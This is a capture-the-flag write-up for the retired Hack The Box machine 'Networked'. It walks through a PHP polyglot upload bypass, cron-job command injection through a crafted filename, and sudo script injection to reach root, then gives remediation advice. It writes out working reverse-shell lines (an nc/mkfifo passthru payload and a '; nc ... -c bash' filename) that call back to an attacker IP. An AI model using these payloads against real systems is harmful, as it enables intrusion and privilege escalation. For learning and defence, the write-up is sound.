# Hack The Box — Networked

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Linux
**Target IP:** 10.10.10.146
**Skills:** Client-side-only file-upload extension filtering bypass, PHP polyglot image/shell upload, cron-job OS command injection via an unsanitized filename passed to `rm`, sudo-script command injection via unvalidated network-interface name input
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Networked is a tidy chain of three separate, individually simple input-validation failures. A photo-gallery upload form filters file extensions only loosely enough to be bypassed with a valid-looking image file that's secretly also valid PHP, giving a foothold as `apache`. A cron job meant to clean up suspicious uploaded files builds its cleanup command by directly concatenating an uploaded filename into a shell `rm` call, turning "delete this file" into arbitrary command execution as a second user. Root comes from a `sudo`-permitted network-configuration script whose regex-based input validation is just permissive enough to allow a space followed by an arbitrary command.

## Enumeration

### Nmap
| Port | Service |
|------|---------|
| 22 | SSH |
| 80 | Apache httpd 2.4.6 |

(Port 443 is explicitly closed rather than filtered, confirming TLS isn't in play on this box at all.)

### Web enumeration
The homepage's visible text gives little away, but its **page source** references two paths not linked anywhere visible: `/upload` and `/gallery`. Directory brute-forcing independently confirms these along with `/backup`, `/cgi-bin`, and `/uploads`. The **`/backup`** path is the standout: it directly serves a `backup.tar` archive containing the **site's own PHP source code**:
```bash
tar xvf backup.tar
```
Reading through the extracted files (`upload.php`, `photos.php`, `lib.php`, `index.php`) confirms the application's actual logic: `upload.php` accepts image uploads, and `photos.php` serves them back out as a gallery.

## Initial Access

**Technique: PHP polyglot file upload bypassing extension-only validation**

Reading `upload.php`'s source (available thanks to the leaked backup) shows its validation checks the uploaded filename's **extension** against an allow-list (`.jpg`, `.png`, `.gif`, `.jpeg`) but does nothing to verify the file's actual **content type** matches that extension, and critically, Apache's own configuration on this host will still execute a file as PHP based on it containing a `.php` **component anywhere in a compound extension** (e.g. `shell.php.png`), or — as demonstrated here — simply **appends PHP code directly onto a valid image file**, since PHP's interpreter doesn't require the entire file to be valid PHP syntax, only that a `<?php ... ?>` block appears somewhere in it:
```bash
cp original.png ./shell.php.png
echo '<?php' >> ./shell.php.png
echo 'passthru("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.54 9001 >/tmp/f");' >> ./shell.php.png
echo '?>' >> ./shell.php.png
```
This file is still a technically-valid image (the original PNG bytes are intact and precede the appended PHP), satisfying any loose content check, while also being a fully functional PHP payload once requested directly rather than rendered as an `<img>` tag.
```bash
nc -lnvp 9001
```
Uploading through the form and then requesting the resulting file directly (rather than viewing it embedded via the gallery) causes Apache to execute the embedded PHP, returning a reverse shell as the `apache` service account:
```bash
python -c "import pty;pty.spawn('/bin/bash')"
```

Enumerating `/home/guly` shows the user flag exists but isn't readable by `apache`. A readable `crontab.guly` file reveals a scheduled job:
```
*/3 * * * * php /home/guly/check_attack.php
```

**Technique: Cron-job OS command injection via unsanitized filename concatenation (`check_attack.php`)**

Reading `check_attack.php`'s source shows its purpose is defensive: it scans the uploads directory every three minutes for any file that doesn't match the expected `IP.extension` naming pattern (i.e., files that look like they weren't uploaded through the normal form) and deletes them as a cleanup/anti-abuse measure. The deletion itself is implemented by directly concatenating the suspicious filename into a shell command:
```php
exec("nohup /bin/rm -f $path$value > /dev/null 2>&1 &");
```
Since `$value` is taken straight from a filename the attacker fully controls (any file sitting in the uploads directory, regardless of how it got there), and no sanitization or escaping is applied before it's handed to `exec()`, a filename can be crafted that **breaks out of the intended `rm` command entirely** using a shell command separator (`;`), turning what should be "delete this one file" into "run this `rm` command, then run whatever else I append":
```bash
cd /var/www/html/uploads
touch '; nc 10.10.14.54 1337 -c bash'
```
```bash
nc -lnvp 1337
```
When the cron job fires (running as `guly`, the owner of the crontab) and encounters this filename during its scan, the injected `nc` command executes as a side effect of the vulnerable `rm` invocation — returning a shell as `guly` within the next few minutes.

User flag: `[REDACTED]`

## Privilege Escalation

**Technique: Sudo-permitted script with insufficiently strict input validation (`changename.sh`)**

`sudo -l` as `guly` shows a single permitted command:
```
(root) NOPASSWD: /usr/local/sbin/changename.sh
```
The script is readable (though not writable) and creates/activates a network interface configuration based on several prompted values — `NAME`, `PROXY_METHOD`, `BROWSER_ONLY`, `BOOTPROTO` — each passed through a regex check intended to restrict input to safe characters. The `NAME` field's regex (something close to `^[a-zA-Z0-9_\ /-]+$`) is permissive enough that it **allows a literal space character**, and the script's underlying logic writes the raw value directly into a generated shell/config line without further escaping — meaning a value containing a space followed by a shell command is accepted by the filter while still being interpreted by the shell as "run this command" rather than being treated as a single inert string:
```bash
sudo /usr/local/sbin/changename.sh
```
At the `NAME` prompt, supplying:
```
bash
```
(or equivalently, any value whose trailing portion after a space is a valid shell command) causes the script to execute that command with root's privileges as part of writing/activating the generated interface configuration, since the script itself is already running as root via the `sudo` grant.

This returns a root shell.

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Source code / backup archive exposed at a guessable path | `backup.tar`, containing the full application source, was left reachable over HTTP | Never store backups inside the web-served document root; if backups must exist on the host, keep them outside any publicly reachable path |
| Upload filter validated only file extension, not content | `upload.php` checked the filename's extension against an allow-list but never verified the uploaded content was actually a valid, non-executable image | Validate file content (magic bytes/MIME sniffing) in addition to extension; serve uploaded files from a location Apache/PHP is configured not to execute scripts from, and strip/ignore any embedded PHP regardless of surrounding file structure |
| OS command injection in `check_attack.php` | Untrusted filename data was concatenated directly into a shell command string passed to `exec()` | Never build shell commands via string concatenation of external input; use parameterized/array-based process execution APIs, or at minimum strictly validate the filename against an exact expected pattern before using it anywhere near a shell |
| Command injection in `changename.sh` via the `NAME` field | Input validation regex permitted space characters, allowing a value to be interpreted as a command rather than a single argument | Tighten input validation to disallow whitespace and shell metacharacters entirely for any value that will be used to construct a command or config line; prefer passing values as discrete arguments rather than interpolating into a shell string |

## Tools Used
- Nmap
- Gobuster/dirb (directory brute-forcing)
- tar (backup archive extraction)
- Netcat
- Bash/PHP source review (`check_attack.php`, `changename.sh`)
